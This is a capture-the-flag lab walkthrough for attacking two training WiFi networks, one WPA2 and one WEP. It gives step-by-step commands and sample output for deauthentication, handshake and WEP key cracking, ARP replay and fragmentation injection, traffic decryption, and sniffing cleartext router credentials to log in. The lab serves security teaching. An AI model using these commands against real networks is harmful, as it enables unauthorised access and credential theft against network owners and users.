# WiFi Hacking Lab — Full Walkthrough

> **This lab has two networks — each with its own flag.**
>
> | Network | Difficulty | Flag Location |
> |---------|-----------|---------------|
> | CorpNet (WPA2-PSK) | Beginner | `http://10.0.0.1` dashboard |
> | CorpNet-Legacy (WEP) | Intermediate | `http://10.0.1.1` dashboard |

---

# Part 1: WPA2 Attack (CorpNet)

> **Difficulty:** Beginner
> **Objective:** Crack a WPA2 network, sniff cleartext HTTP credentials, and capture the flag from a router admin panel.
> **Flag:** Found on the router dashboard after login.

---

## Lab Overview

You are dropped into a Kali Linux attacker box with **9 wireless interfaces** (`wlan1`–`wlan9`). A corporate WiFi network called **CorpNet** is broadcasting nearby, protected with WPA2-PSK. A client device is connected to this network and periodically sends cleartext HTTP login requests to the router's admin panel.

Your mission:
1. Discover and crack the WiFi password
2. Decrypt captured traffic or sniff the network to find HTTP login credentials
3. Access the router admin dashboard and capture the flag

### What You Have

| Resource | Details |
|----------|---------|
| Attack interfaces | `wlan1`–`wlan8` (manual/aircrack), `wlan9` (NetworkManager GUI) |
| Wordlist | `/opt/wordlists/rockyou-top10k.txt` |
| Loot directory | `/opt/loot/` (shared volume, persists outside container) |
| Tools | aircrack-ng suite, Wireshark, tshark, tcpdump, hashcat, nmap, curl |

---

## Step 1 — Enable Monitor Mode

Before you can sniff wireless traffic, you need to put one of your interfaces into **monitor mode**. Monitor mode allows the wireless card to capture all frames in the air, not just those addressed to it.

We will use `wlan1` for monitoring and attacking, and keep the others available for later (connecting to the network, sniffing, etc.).

```bash
# Take the interface down
ip link set wlan1 down

# Switch from managed mode to monitor mode
iw dev wlan1 set type monitor

# Bring it back up
ip link set wlan1 up
```

**Verify** monitor mode is active:

```bash
iw dev wlan1 info
```

You should see `type monitor` in the output. Alternatively:

```bash
iwconfig wlan1
```

Should show `Mode:Monitor`.

> **Why not `airmon-ng start wlan1`?**
> You can use that too — it does the same thing under the hood. The manual method gives you more control and avoids interface renaming surprises (like `wlan1mon`). In this lab, both approaches work.

---

## Step 2 — Discover Networks with airodump-ng

Now that `wlan1` is in monitor mode, use `airodump-ng` to scan for nearby access points and see which clients are connected.

### 2a — Initial Scan (All Channels)

```bash
airodump-ng wlan1
```

Let this run for **5–10 seconds**. You will see output like:

```
 CH  6 ][ Elapsed: 6 s

 BSSID              PWR  Beacons  #Data  CH  ENC   CIPHER  AUTH  ESSID
 DC:A6:32:F1:4E:B0  -20       15     8   6  WPA2  CCMP    PSK   CorpNet

 BSSID              STATION            PWR  Rate  Lost  Packets  Notes
 DC:A6:32:F1:4E:B0  XX:XX:XX:XX:XX:XX  -18  54-54     0      12
```

**Key information to note:**

| Field | Value | Meaning |
|-------|-------|---------|
| BSSID | `DC:A6:32:F1:4E:B0` | The AP's MAC address |
| CH | `6` | The WiFi channel |
| ENC | `WPA2` | Encryption type |
| ESSID | `CorpNet` | Network name |
| STATION | `XX:XX:XX:XX:XX:XX` | A connected client (target for deauth) |

Press `Ctrl+C` to stop the scan once you have identified the target.

### 2b — Targeted Capture (Locked to Channel + BSSID)

Now start a **focused capture** on the target AP's channel, writing packets to a file:

```bash
airodump-ng -c 6 --bssid DC:A6:32:F1:4E:B0 -w /opt/loot/capture wlan1
```

**Flags explained:**
- `-c 6` — lock to channel 6 (no channel hopping, much better capture quality)
- `--bssid DC:A6:32:F1:4E:B0` — filter only packets from/to CorpNet
- `-w /opt/loot/capture` — write captured packets to `/opt/loot/capture-01.cap`

**Leave this running** in the current terminal. You need it capturing while you perform the deauthentication attack in the next step.

> **Tip:** Open a second terminal tab/window for the next step. If using SSH: open another session. If using RDP: open another xfce4-terminal tab.

---

## Step 3 — Deauthentication Attack (Force WPA2 Handshake)

The WPA2 4-way handshake only happens when a client connects (or reconnects) to the AP. Since the client is already connected, we need to **force it to disconnect** by sending forged deauthentication frames. The client will automatically reconnect, and `airodump-ng` will capture the handshake.

In your **second terminal**, run:

```bash
aireplay-ng -0 10 -a DC:A6:32:F1:4E:B0 wlan1
```

**Flags explained:**
- `-0 10` — send 10 deauthentication frames (`-0` is shorthand for `--deauth`)
- `-a DC:A6:32:F1:4E:B0` — target access point BSSID

You can optionally specify the client's MAC with `-c XX:XX:XX:XX:XX:XX` for a targeted deauth (more reliable, less noisy), but a broadcast deauth works fine in this lab.

**What happens:**
1. `aireplay-ng` sends 10 deauth frames to the AP (or a specific client)
2. The client gets disconnected
3. The client's script detects the disconnection and automatically reconnects
4. During reconnection, the WPA2 4-way handshake is exchanged
5. `airodump-ng` (still running in the first terminal) captures it

**Watch the airodump-ng window** — when the handshake is captured, you will see:

```
 CH  6 ][ Elapsed: 30 s ][ WPA handshake: DC:A6:32:F1:4E:B0
```

The `WPA handshake: DC:A6:32:F1:4E:B0` message confirms success.

> **If the handshake is not captured on the first try:**
> - Wait 10–15 seconds for the client to reconnect, then deauth again
> - Try sending more frames: `aireplay-ng -0 20 -a DC:A6:32:F1:4E:B0 wlan1`
> - The client reconnects every ~10 seconds after disconnection

---

## Step 4 — Stop the Capture

Once you see `WPA handshake` in the airodump-ng output, go back to the **first terminal** and press `Ctrl+C` to stop the capture.

Your capture files are now in `/opt/loot/`:

```bash
ls -la /opt/loot/capture-01.*
```

You should see:
- `capture-01.cap` — the packet capture (this is what we crack)
- `capture-01.csv` — CSV summary of APs and clients
- `capture-01.kismet.csv` — Kismet-format summary
- `capture-01.kismet.netxml` — Kismet XML

The `.cap` file is all you need for the next steps.

---

## Step 5 — Crack the WPA2 Handshake with aircrack-ng

Now use `aircrack-ng` to perform a **dictionary attack** against the captured handshake. The password is weak and exists in the provided wordlist.

```bash
aircrack-ng -w /opt/wordlists/rockyou-top10k.txt /opt/loot/capture-01.cap
```

**Flags explained:**
- `-w /opt/wordlists/rockyou-top10k.txt` — wordlist to use
- `/opt/loot/capture-01.cap` — the capture file containing the handshake

This should complete in seconds. The output will show:

```
                               Aircrack-ng 1.7

      [00:00:01] 1876/10000 keys tested (1523.41 k/s)

      Time left: 5 seconds                              18.76%

                        KEY FOUND! [ sunshine1 ]

      Master Key     : XX XX XX XX XX XX XX XX XX XX XX XX XX XX XX XX
                       XX XX XX XX XX XX XX XX XX XX XX XX XX XX XX XX

      Transient Key  : XX XX XX XX XX XX XX XX XX XX XX XX XX XX XX XX
                       ...

      EAPOL HMAC     : XX XX XX XX XX XX XX XX XX XX XX XX XX XX XX XX
```

**The WiFi password is `sunshine1`.**

> **Alternative: Crack with hashcat (GPU-accelerated)**
>
> For larger wordlists or stronger passwords, convert the cap to hashcat format:
> ```bash
> # Convert .cap to .hc22000 (hashcat format)
> hcxpcapngtool -o /opt/loot/hash.hc22000 /opt/loot/capture-01.cap
>
> # Crack with hashcat (mode 22000 = WPA-PBKDF2-PMKID+EAPOL)
> hashcat -m 22000 /opt/loot/hash.hc22000 /opt/wordlists/rockyou-top10k.txt
> ```
> In this lab, `aircrack-ng` is sufficient since the password is in the top 10k.

---

## Step 6 — Decrypt the Capture File with airdecap-ng

Now that you have the WPA2 password, you can **decrypt the captured traffic** to see what was being transmitted over the network. This is useful for extracting the HTTP credentials the client was sending.

```bash
airdecap-ng -e CorpNet -p sunshine1 /opt/loot/capture-01.cap
```

**Flags explained:**
- `-e CorpNet` — the ESSID (network name)
- `-p sunshine1` — the WPA2 passphrase
- `/opt/loot/capture-01.cap` — the encrypted capture file

This creates a new file: `/opt/loot/capture-01-dec.cap` — this is the **decrypted** version of the capture containing the actual plaintext payloads.

Output:

```
Total number of stations seen            2
Total number of packets read           XXX
Total number of WEP data packets         0
Total number of WPA data packets       XXX
Number of plaintext data packets         0
Number of decrypted WPA packets        XXX
```

> **Note:** `airdecap-ng` can only decrypt packets for which the 4-way handshake was captured. If the client was already connected before your capture started, only traffic after the re-handshake (post-deauth) will be decryptable.

---

## Step 7 — Extract HTTP Credentials with Wireshark / tshark

The client sends cleartext HTTP POST requests to the router every 30 seconds with login credentials. Now that you have the decrypted capture, you can extract these credentials.

### Option A: tshark (Command Line)

```bash
# Look for HTTP POST requests containing login data
tshark -r /opt/loot/capture-01-dec.cap -Y "http.request.method == POST" -T fields -e http.host -e http.request.uri -e http.file_data
```

This should reveal something like:

```
10.0.0.1    /login    username=admin&password=admin
```

**Alternative tshark commands for analysis:**

```bash
# Show all HTTP requests
tshark -r /opt/loot/capture-01-dec.cap -Y "http" -T fields -e http.request.method -e http.host -e http.request.uri

# Show full HTTP request details
tshark -r /opt/loot/capture-01-dec.cap -Y "http.request.method == POST" -V | grep -A5 "Form"

# Search for any credentials/form data in the raw payload
tshark -r /opt/loot/capture-01-dec.cap -Y "http.request.method == POST" -T fields -e urlencoded-form.key -e urlencoded-form.value
```

### Option B: Wireshark (GUI — via RDP)

If you are connected via RDP to the attacker box:

1. Open **Wireshark** from the application menu (or run `wireshark &` in terminal)
2. Go to **File → Open** and load `/opt/loot/capture-01-dec.cap`
3. In the display filter bar, type: `http.request.method == POST`
4. Click on the POST request to `/login`
5. In the packet details pane, expand **HTML Form URL Encoded**
6. You will see: `username=admin` and `password=admin`

Alternatively, right-click any HTTP packet → **Follow → HTTP Stream** to see the full request/response conversation.

### Option C: Quick and dirty with strings/grep

```bash
strings /opt/loot/capture-01-dec.cap | grep -i "username\|password"
```

**The router admin credentials are `admin` / `admin`.**

---

## Step 8 — Connect to the WiFi Network

Now that you have the WiFi password, switch your attack interface back to **managed mode** and connect to CorpNet.

### Option A: Command Line (wlan1)

```bash
# Switch wlan1 back to managed mode
ip link set wlan1 down
iw dev wlan1 set type managed
ip link set wlan1 up

# Connect using wpa_supplicant
wpa_supplicant -i wlan1 -c <(wpa_passphrase "CorpNet" "sunshine1") -B

# Get an IP address via DHCP
dhclient wlan1
```

Verify the connection:

```bash
# Check your IP (should be 10.0.0.x)
ip addr show wlan1

# Ping the router
ping -c 3 10.0.0.1
```

### Option B: NetworkManager GUI (wlan9 — via RDP)

If you are connected via RDP:

1. Click the **WiFi icon** in the system tray (top-right panel)
2. Select **CorpNet** from the list of available networks
3. Enter the password: `sunshine1`
4. Click **Connect**

> `wlan9` is the only interface managed by NetworkManager — the others are excluded so they do not interfere with aircrack-ng operations.

---

## Step 9 — Access the Router Admin Dashboard and Capture the Flag

With the WiFi password (`sunshine1`) and the admin credentials (`admin` / `admin`), you can now access the router's admin panel.

### Option A: curl (Command Line)

```bash
# Login and follow redirect to dashboard
curl -s -c /tmp/cookies -b /tmp/cookies \
    -X POST http://10.0.0.1/login \
    -d "username=admin&password=admin" \
    -L
```

This will output the dashboard HTML containing the flag. Look for `FLAG{...}` in the output.

To extract just the flag:

```bash
curl -s -c /tmp/cookies -b /tmp/cookies \
    -X POST http://10.0.0.1/login \
    -d "username=admin&password=admin" \
    -L | grep -oP 'FLAG\{[^}]+\}'
```

### Option B: Chromium Browser (via RDP)

1. Open **Chromium** from the application menu or taskbar
2. Navigate to `http://10.0.0.1`
3. You will see a login page — enter:
   - **Username:** `admin`
   - **Password:** `admin`
4. Click **Login**
5. The dashboard page will display the flag

---

## Summary

| Step | Action | Tool | Key Result |
|------|--------|------|------------|
| 1 | Monitor mode | `iw` | `wlan1` ready to sniff |
| 2 | Discover networks | `airodump-ng` | Found CorpNet on CH 6, BSSID `DC:A6:32:F1:4E:B0` |
| 3 | Deauth attack | `aireplay-ng` | Forced client reconnect, captured WPA2 handshake |
| 4 | Stop capture | `Ctrl+C` | Saved `capture-01.cap` |
| 5 | Crack password | `aircrack-ng` | Password: `sunshine1` |
| 6 | Decrypt traffic | `airdecap-ng` | Created `capture-01-dec.cap` with plaintext payloads |
| 7 | Extract creds | `tshark` / Wireshark | Router creds: `admin` / `admin` |
| 8 | Connect to WiFi | `wpa_supplicant` / NetworkManager | Got IP on 10.0.0.0/24 |
| 9 | Capture the flag | `curl` / Chromium | **FLAG found on dashboard** |

---

## Attack Flow Diagram

```
 [Attacker: wlan1]                    [AP: CorpNet]              [Client]
       |                                    |                        |
       |--- monitor mode ----------------->|                        |
       |                                    |                        |
       |<-- airodump-ng (discover) --------|--- beacons ---------->|
       |    BSSID, CH, ESSID               |                        |
       |                                    |                        |
       |--- airodump-ng -c 6 -w capture -->|                        |
       |    (focused capture running)       |                        |
       |                                    |                        |
       |=== aireplay-ng -0 (deauth) ======>|======= deauth =======>|
       |                                    |                        |
       |                                    |<== reconnect =========|
       |<-- WPA2 4-way handshake --------- |<=====================>|
       |    (captured!)                     |                        |
       |                                    |                        |
       |--- aircrack-ng (dictionary) ----> PASSWORD: sunshine1      |
       |                                    |                        |
       |--- airdecap-ng (decrypt .cap) --> plaintext traffic        |
       |                                    |                        |
       |--- tshark (extract HTTP POST) --> username=admin           |
       |                                    password=admin           |
       |                                    |                        |
       |--- wpa_supplicant (connect) ----->|                        |
       |    IP: 10.0.0.x                   |                        |
       |                                    |                        |
       |--- curl/browser http://10.0.0.1 ->|                        |
       |    login with admin/admin          |                        |
       |<-- FLAG{...} --------------------|                        |
```

---

## WPA2 Concepts Covered

- **Monitor mode**: Switching a wireless interface to passively capture all frames
- **Wireless reconnaissance**: Using `airodump-ng` to enumerate APs, channels, encryption, and connected clients
- **Deauthentication attack**: Sending forged 802.11 management frames to disconnect clients (IEEE 802.11 has no authentication for management frames in WPA2)
- **WPA2 4-way handshake**: The EAPOL exchange that proves knowledge of the PSK — capturing this is required for offline cracking
- **Dictionary attack**: Testing a wordlist against the captured handshake (PBKDF2-SHA1 with 4096 iterations)
- **Traffic decryption**: Using `airdecap-ng` with the known PSK to decrypt WPA2-encrypted frames
- **Cleartext protocol exploitation**: HTTP transmits form data (including passwords) in plaintext — this is why HTTPS matters
- **Post-exploitation**: Using gathered credentials to access additional systems (lateral movement)

---

# Part 2: WEP Attack (CorpNet-Legacy)

> **Difficulty:** Intermediate
> **Objective:** Crack a WEP-protected network using IV collection attacks and capture the flag from the router admin panel.
> **Flag:** Found on the router dashboard at `http://10.0.1.1` after login.

---

## Lab Overview

A legacy corporate WiFi network called **CorpNet-Legacy** is broadcasting on channel 3, protected with WEP (Open System Authentication). A client device is connected and periodically sends ARP requests and HTTP login requests, generating WEP-encrypted IVs.

### What You Have

| Resource | Details |
|----------|---------|
| Target SSID | CorpNet-Legacy |
| Target BSSID | DC:A6:32:F1:4E:C1 |
| Security | WEP (40-bit key) |
| Channel | 3 |
| Gateway | 10.0.1.1 |
| WEP wordlist | `/opt/wordlists/wep-keys.txt` (1000 hex keys) |

---

## Step 1 — Enable Monitor Mode

```bash
ip link set wlan1 down
iw dev wlan1 set type monitor
ip link set wlan1 up
```

---

## Step 2 — Discover the WEP Network

```bash
airodump-ng wlan1
```

You should see CorpNet-Legacy on channel 3 with WEP encryption. Note the BSSID.

---

## Step 3 — Capture WEP IVs

Lock to channel 3 and start capturing:

```bash
airodump-ng -c 3 --bssid DC:A6:32:F1:4E:C1 -w /opt/loot/wep_capture wlan1
```

Leave this running. The `#Data` column shows the number of captured IVs. You need at least **~20,000 IVs** for a reliable crack (PTW method), or **~40,000+** for the older Korek method.

---

## Step 4 — Accelerate IV Collection (ARP Replay Attack)

The client generates some traffic, but it's slow. Speed up IV collection with an ARP replay attack.

### 4a — Fake Authentication

First, associate with the AP (required for injection):

```bash
aireplay-ng -1 0 -e "CorpNet-Legacy" -a DC:A6:32:F1:4E:C1 wlan1
```

### 4b — ARP Replay

```bash
aireplay-ng -3 -b DC:A6:32:F1:4E:C1 wlan1
```

This captures an ARP request from the network and replays it repeatedly, causing the AP to respond with new IVs each time. Watch the `#Data` count in airodump-ng climb rapidly.

> **Alternative attacks for IV generation:**
>
> **Fragmentation attack** (works without existing traffic):
> ```bash
> aireplay-ng -5 -b DC:A6:32:F1:4E:C1 wlan1
> packetforge-ng -0 -a DC:A6:32:F1:4E:C1 -h <YOUR_MAC> \
>   -l 255.255.255.255 -k 10.0.1.1 -y fragment*.xor -w /opt/loot/forged_arp.cap
> aireplay-ng -2 -r /opt/loot/forged_arp.cap wlan1
> ```
>
> **ChopChop attack** (alternative to fragmentation):
> ```bash
> aireplay-ng -4 -b DC:A6:32:F1:4E:C1 wlan1
> # Then forge and inject as above
> ```

---

## Step 5 — Crack the WEP Key

Once you have enough IVs (~20,000+), crack the key:

```bash
aircrack-ng /opt/loot/wep_capture-01.cap
```

The output will show:

```
                                 Aircrack-ng 1.7

                 [00:00:01] Tested XXX keys (got XXXXX IVs)

   KB    depth   byte(vote)
    0    0/  1   33(XXX) ...
    1    0/  1   44(XXX) ...
    2    0/  1   55(XXX) ...
    3    0/  1   22(XXX) ...
    4    0/  1   11(XXX) ...

             KEY FOUND! [ 33:44:55:22:11 ]
	Decrypted correctly: 100%
```

**The WEP key is `33:44:55:22:11`.**

> **Alternative: Bruteforce with wordlist**
> ```bash
> python3 /opt/wep-bruteforce.py /opt/loot/wep_capture-01.cap /opt/wordlists/wep-keys.txt
> ```

---

## Step 6 — Connect to the WEP Network

```bash
ip link set wlan1 down
iw dev wlan1 set type managed
ip link set wlan1 up

iwconfig wlan1 essid "CorpNet-Legacy" key 3344-5522-11
dhclient wlan1
```

Verify:

```bash
ip addr show wlan1
ping -c 3 10.0.1.1
```

---

## Step 7 — Access the Router and Capture the Flag

```bash
curl -s -c /tmp/cookies -b /tmp/cookies \
    -X POST http://10.0.1.1/login \
    -d "username=admin&password=admin" \
    -L | grep -oP 'FLAG\{[^}]+\}'
```

Or open Chromium via RDP and browse to `http://10.0.1.1`.

**The flag is `FLAG{w3p_1s_d3ad_l0ng_l1v3_wpa3}`.**

---

## WEP Attack Summary

| Step | Action | Tool | Key Result |
|------|--------|------|------------|
| 1 | Monitor mode | `iw` | `wlan1` ready to sniff |
| 2 | Discover networks | `airodump-ng` | Found CorpNet-Legacy on CH 3 |
| 3 | Capture IVs | `airodump-ng` | Collecting WEP initialization vectors |
| 4 | ARP replay | `aireplay-ng` | Rapid IV generation |
| 5 | Crack WEP key | `aircrack-ng` | Key: `33:44:55:22:11` |
| 6 | Connect | `iwconfig` | Got IP on 10.0.1.0/24 |
| 7 | Capture flag | `curl` / Chromium | **FLAG found on dashboard** |

---

## WEP Concepts Covered

- **WEP encryption weaknesses**: WEP uses RC4 with weak IV generation, making statistical key recovery possible
- **IV collection**: Each WEP-encrypted packet leaks information about the key through its initialization vector
- **ARP replay attack**: Replaying captured ARP packets to force the AP to generate new IVs rapidly
- **Fragmentation attack**: Obtaining a keystream fragment to forge arbitrary packets without knowing the full key
- **ChopChop attack**: Decrypting a WEP packet one byte at a time without knowing the key
- **PTW attack**: Pyshkin-Tews-Weinmann statistical attack — needs only ~20,000 IVs (much faster than original FMS/Korek)
- **Why WEP is broken**: The fundamental design flaw is reusing short IVs with RC4, making key recovery inevitable given enough traffic
